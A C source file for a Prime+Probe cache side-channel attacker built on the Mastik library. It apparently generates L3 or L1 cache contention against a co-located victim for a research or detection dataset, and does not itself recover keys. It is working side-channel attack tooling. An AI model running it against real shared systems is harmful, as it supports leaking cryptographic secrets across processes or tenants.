/* Prime+Probe attacker for the standard-tools collection path.
 *
 * A thin driver around Mastik's Prime+Probe primitives. Default is L3 (last-level
 * cache) P+P, because the attacker and victim sit on different physical cores: L1
 * and L2 are private per core, so only the shared L3 lets a cross-core attacker
 * contend with the victim. (L1 P+P here touched the attacker's own core and left
 * the victim's counters unchanged — the shared cache is the only cross-core
 * channel.) --level 1 keeps L1 P+P for the same-core / SMT-sibling case.
 *
 * It primes and repeatedly probes the monitored cache sets, continuously, for the
 * session duration — a real contention footprint concurrent with the victim. It
 * does not recover the key; the attack's effect is read from the victim's
 * recorded counters, not from a guess.
 *
 * Build: make -C workloads standard   (links libmastik from third_party)
 */

#define _GNU_SOURCE
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>

#include <mastik/l1.h>
#include <mastik/l3.h>
#include <mastik/util.h>

static volatile sig_atomic_t g_stop = 0;
static void on_signal(int s) { (void)s; g_stop = 1; }

static uint64_t now_ns(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (uint64_t)ts.tv_sec * 1000000000ULL + ts.tv_nsec;
}

int main(int argc, char **argv) {
    double duration = 60.0;
    int batch = 2000;        /* probe records per Mastik call before re-checking time */
    int level = 3;           /* 3 = LLC (cross-core), 1 = L1 (same core only) */
    int set_stride = 4;      /* L3: monitor every Nth set; denser = more contention */

    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--duration") && i + 1 < argc) duration = atof(argv[++i]);
        else if (!strcmp(argv[i], "--batch") && i + 1 < argc) batch = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--level") && i + 1 < argc) level = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--set-stride") && i + 1 < argc) set_stride = atoi(argv[++i]);
        else if (!strcmp(argv[i], "-h") || !strcmp(argv[i], "--help")) {
            printf("usage: %s [--level 1|3] [--duration S] [--batch N] [--set-stride N]\n", argv[0]);
            return 0;
        } else { fprintf(stderr, "unknown option: %s\n", argv[i]); return 2; }
    }
    if (batch < 1) batch = 1;
    if (set_stride < 1) set_stride = 1;

    signal(SIGINT, on_signal);
    signal(SIGTERM, on_signal);

    const uint64_t t_end = now_ns() + (uint64_t)(duration * 1e9);
    unsigned long long rounds = 0;

    if (level == 1) {
        l1pp_t l1 = l1_prepare(NULL);
        if (!l1) { fprintf(stderr, "pp_attacker: l1_prepare failed\n"); return 1; }
        int nsets = l1_getmonitoredset(l1, NULL, 0);
        uint16_t *res = calloc((size_t)batch * nsets, sizeof(uint16_t));
        if (!res) { fprintf(stderr, "pp_attacker: out of memory\n"); return 1; }
        for (size_t i = 0; i < (size_t)batch * nsets; i += 4096 / sizeof(uint16_t)) res[i] = 1;
        while (!g_stop && now_ns() < t_end) { l1_repeatedprobe(l1, batch, res, 0); rounds++; }
        printf("pp_attacker: L1 P+P, %llu batches x %d over %d sets, ~%.1fs\n",
               rounds, batch, nsets, duration);
        return 0;
    }

    /* L3 (LLC) Prime+Probe: the cross-core channel. */
    l3pp_t l3 = l3_prepare(NULL, NULL);
    if (!l3) { fprintf(stderr, "pp_attacker: l3_prepare failed\n"); return 1; }
    int nsets = l3_getSets(l3);
    if (nsets <= 0) { fprintf(stderr, "pp_attacker: l3_getSets returned %d\n", nsets); return 1; }
    int nmon = 0;
    for (int i = 0; i < nsets; i += set_stride) { l3_monitor(l3, i); nmon++; }
    if (nmon <= 0) { fprintf(stderr, "pp_attacker: no L3 sets monitored\n"); return 1; }

    uint16_t *res = calloc((size_t)batch * nmon, sizeof(uint16_t));
    if (!res) { fprintf(stderr, "pp_attacker: out of memory (%d sets)\n", nmon); return 1; }
    for (size_t i = 0; i < (size_t)batch * nmon; i += 4096 / sizeof(uint16_t)) res[i] = 1;

    while (!g_stop && now_ns() < t_end) { l3_repeatedprobe(l3, batch, res, 0); rounds++; }
    printf("pp_attacker: L3 P+P, %llu batches x %d records over %d of %d LLC sets (stride %d), ~%.1fs\n",
           rounds, batch, nmon, nsets, set_stride, duration);
    l3_release(l3);
    return 0;
}
